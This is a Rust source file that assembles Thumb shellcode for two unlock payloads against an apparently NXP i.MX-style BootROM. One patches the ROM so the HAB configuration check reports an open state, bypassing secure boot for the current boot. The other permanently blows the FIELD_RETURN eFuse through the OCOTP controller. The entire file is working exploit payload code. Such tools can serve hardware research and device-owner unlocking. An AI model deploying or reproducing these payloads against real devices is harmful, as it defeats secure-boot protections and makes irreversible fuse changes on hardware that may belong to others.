//! Thumb shellcode for the two unlock modes.

use crate::addresses::TargetAddresses;
use crate::error::Error;
use crate::thumb::{Assembler, COND_MI};

/// `movs r0, #0xf0; bx lr`, encoded as a little-endian word.
const HAB_CONFIG_PATCH: u32 = 0x4770_20f0;

/// Build shellcode that disables the I-cache and patches the BootROM.
///
/// The patch makes `HAB_GET_CONFIG` return `0xf0` for the current boot.
pub fn assemble_rom_patch(addresses: &TargetAddresses, base: u32) -> Result<Vec<u8>, Error> {
    let mut asm = Assembler::new(base);

    // Disable the I-cache so a second exploit in this boot cannot run stale code.
    asm.dsb_sy();
    asm.isb_sy();
    asm.ldr_literal(0, 0xe000_ed14);
    asm.ldr_offset(1, 0, 0);
    asm.bic_r1_bit17();
    asm.str_offset(1, 0, 0);
    asm.dsb_sy();
    asm.isb_sy();
    asm.ldr_literal(0, 0xe000_ef50);
    asm.movs_imm(1, 0);
    asm.str_offset(1, 0, 0);
    asm.dsb_sy();
    asm.isb_sy();

    // Restore the USB device pointer. The next EHCI interrupt uses it.
    asm.ldr_literal(1, addresses.usb_dev);
    asm.ldr_literal(0, addresses.sdp_dev);
    asm.str_offset(1, 0, 0);

    // Select the ROMC patch registers at ROMC base + 0xd4.
    asm.ldr_literal(0, addresses.romc_base);
    asm.adds_imm(0, 0xd4);

    // Program the data patch and the patch address.
    asm.ldr_literal(1, HAB_CONFIG_PATCH);
    asm.str_offset(1, 0, 0x1c);
    asm.ldr_literal(1, addresses.hab_get_config_fn);
    asm.str_offset(1, 0, 0x2c);

    // Enable patch 0 and select data patch mode.
    asm.movs_imm(1, 1);
    asm.str_offset(1, 0, 0x28);
    asm.str_offset(1, 0, 0x20);

    // Return kStatus_USB_Success. The caller discards this value.
    asm.movs_imm(0, 0);
    asm.bx_lr();
    asm.finish()
}

/// Build shellcode that blows the `FIELD_RETURN` eFuse and resets to SDP.
pub fn assemble_field_return(addresses: &TargetAddresses, base: u32) -> Result<Vec<u8>, Error> {
    let mut asm = Assembler::new(base);

    asm.ldr_literal(0, addresses.ocotp_base);

    // Wait for OCOTP_CTRL.BUSY (bit 8) to clear.
    asm.label("wait_ready")?;
    asm.ldr_offset(1, 0, 0);
    asm.lsls_imm(1, 1, 23);
    asm.branch_cond(COND_MI, "wait_ready");

    // Skip programming when FIELD_RETURN is already blown.
    asm.ldr_w_offset(1, 0, 0x400);
    asm.lsls_imm(1, 1, 0);
    asm.branch_cond(COND_MI, "reset");

    // Set the OCOTP timing registers.
    asm.ldr_literal(1, addresses.ocotp_timing);
    asm.str_offset(1, 0, 0x10);
    asm.ldr_literal(1, addresses.ocotp_timing2);
    asm.str_w_offset(1, 0, 0x100);

    // Clear WR_UNLOCK, ERROR and ADDR with OCOTP_CTRL_CLR.
    asm.ldr_literal(1, 0xffff_023f);
    asm.str_offset(1, 0, 0x8);

    // Set ADDR (eFuse 0) and WR_UNLOCK with OCOTP_CTRL_SET.
    asm.ldr_literal(1, 0x3e77_0000);
    asm.str_offset(1, 0, 0x4);

    // Blow FIELD_RETURN (bit 31).
    asm.mov_r1_bit31();
    asm.str_offset(1, 0, 0x20);

    // Wait for the eFuse write to complete.
    asm.label("wait_done")?;
    asm.ldr_offset(1, 0, 0);
    asm.lsls_imm(1, 1, 23);
    asm.branch_cond(COND_MI, "wait_done");

    asm.label("reset")?;
    // Call runBootloader() through the BootROM API root.
    asm.ldr_literal(1, addresses.romapi_root);
    asm.ldr_offset(1, 1, 0);
    asm.ldr_offset(1, 1, 8);
    asm.adr(0, "blarg");
    asm.blx(1);

    asm.label("spin")?;
    asm.branch("spin");

    asm.align_code_to_word();
    asm.label("blarg")?;
    asm.word(0xeb10_0000);

    asm.finish()
}
